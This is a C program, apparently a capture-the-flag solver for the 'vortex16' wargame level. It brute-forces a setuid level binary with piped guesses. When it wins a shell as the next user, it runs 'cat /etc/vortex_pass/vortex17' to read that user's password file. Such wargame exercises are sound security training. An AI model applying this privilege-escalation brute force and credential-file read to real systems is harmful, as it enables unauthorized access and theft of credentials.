/* g16.c - vortex16 pump grinder (re-earn round, 2026-12-08)
 * Runs INSIDE /run/user/5016 as vortex16 (the only writable+exec dir left).
 * Mechanism: /vortex/vortex16 holds ONE key per process; every 16-byte guess
 * gets MD5-Hamming-counted; >=100/128 -> setresuid(vortex17)+execlp("sh").
 * Design: fork/execl the level with pipes; parent floods guesses (metachar-free
 * pool: 0x01-0x08 + 0x80-0xff, no NUL/newline/space;<>|&;$`"'\ ) while a
 * drain thread eats the count replies and sniffs for "WON!". On win, the child
 * IS a vortex17 shell on our pipe: we type the command block
 *   id; cat /etc/vortex_pass/vortex17; cat /etc/vortex_pass/vortex17; echo GRIND-PW-DONE
 * and pump the shell's stdout to our own stdout (the pty). No file redirects:
 * the vortex17 shell cannot write anywhere vortex16 can read back. Progress
 * line every 300s.
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <pthread.h>
#include <signal.h>
#include <sys/wait.h>
#include <time.h>
#include <errno.h>

static int c2p_r = -1;          /* child stdout read end (drained) */
static volatile int won = 0;    /* set when drain sees "WON!" */
static unsigned long total = 0; /* total guesses across attempts */

static void *drain(void *arg) {
    (void)arg;
    unsigned char b[4096];
    int carry = 0;
    while (1) {
        int g = read(c2p_r, b, sizeof b);
        if (g <= 0 || won) break;   /* stop draining once we win: the pump owns the pipe */
        /* sniff for "WON!" (57 4f 4e 21) possibly split across reads */
        for (int i = 0; i < g; i++) {
            if (b[i] == 0x57) carry = 1;
            else if (carry == 1 && b[i] == 0x4f) carry = 2;
            else if (carry == 2 && b[i] == 0x4e) carry = 3;
            else if (carry == 3 && b[i] == 0x21) { won = 1; carry = 0; }
            else carry = 0;
        }
    }
    return NULL;
}

int main(void) {
    setvbuf(stdout, NULL, _IONBF, 0);
    signal(SIGPIPE, SIG_IGN);   /* a dead child's pipe must not kill the grinder */
    time_t t0 = time(NULL);
    time_t tlast = t0;
    while (1) {
        int p2c[2], c2p[2];
        if (pipe(p2c) || pipe(c2p)) { perror("pipe"); return 1; }
        pid_t pid = fork();
        if (pid == 0) {
            close(p2c[1]); close(c2p[0]);
            dup2(p2c[0], 0); dup2(c2p[1], 1);
            int dn = open("/dev/null", O_WRONLY);
            dup2(dn, 2);
            execl("/vortex/vortex16", "/vortex/vortex16", (char*)NULL);
            _exit(127);
        }
        close(p2c[0]); close(c2p[1]);
        c2p_r = c2p[0];
        won = 0;
        pthread_t th;
        pthread_create(&th, NULL, drain, NULL);
        /* flood guesses */
        unsigned char guess[16];
        while (!won) {
            for (int i = 0; i < 16; i++) {
                unsigned x = (unsigned)((total + 1) * 2654435761u + (unsigned)i * 40503u);
                x ^= x >> 13;
                guess[i] = (x & 1) ? (unsigned char)(0x80 + (x % 128)) : (unsigned char)(1 + (x % 8));
            }
            if (write(p2c[1], guess, 16) != 16) break;
            total++;
            time_t now = time(NULL);
            if (now - tlast >= 300) {
                printf("[%lu] alive total=%lu rate=%.0f/s\n",
                       (unsigned long)now, total, (double)total / (double)(now - t0));
                tlast = now;
            }
        }
        if (won) {
            printf("[%lu] *** WON! after %lu guesses (%.0f/s avg) - typing command block\n",
                   (unsigned long)time(NULL), total,
                   (double)total / (double)(time(NULL) - t0 + 1));
            /* leading \n ends the pending noise line; then the real command.
             * NO file redirects: the win shell runs as uid vortex17 which can
             * write NOWHERE we can read back (vortex16-only dirs, /tmp without
             * o+x). The password must come back through the pipe -> pty. */
            write(p2c[1], "\n", 1);
            const char *cmd =
                "id; cat /etc/vortex_pass/vortex17; cat /etc/vortex_pass/vortex17; echo GRIND-PW-DONE\n";
            write(p2c[1], cmd, strlen(cmd));
            /* pump the win shell's stdout (c2p) to OUR stdout (the pty) until
             * EOF: the id + password + done-marker appear in the session log */
            close(p2c[1]);          /* EOF the shell's stdin after the block */
            unsigned char b[4096];
            int g;
            while ((g = read(c2p[0], b, sizeof b)) > 0) {
                ssize_t off = 0;
                while (off < g) {
                    ssize_t w = write(1, b + off, g - off);
                    if (w <= 0) break;
                    off += w;
                }
            }
            close(c2p[0]);
            int st; waitpid(pid, &st, 0);
            printf("[%lu] win shell finished - password above\n",
                   (unsigned long)time(NULL));
            return 0;
        }
        /* child died (miss-exit or crash): reap and retry */
        close(p2c[1]);
        pthread_join(th, NULL);
        close(c2p[0]);
        int st; waitpid(pid, &st, 0);
        printf("[%lu] child died after %lu total; respawning\n",
               (unsigned long)time(NULL), total);
        sleep(1);
    }
}
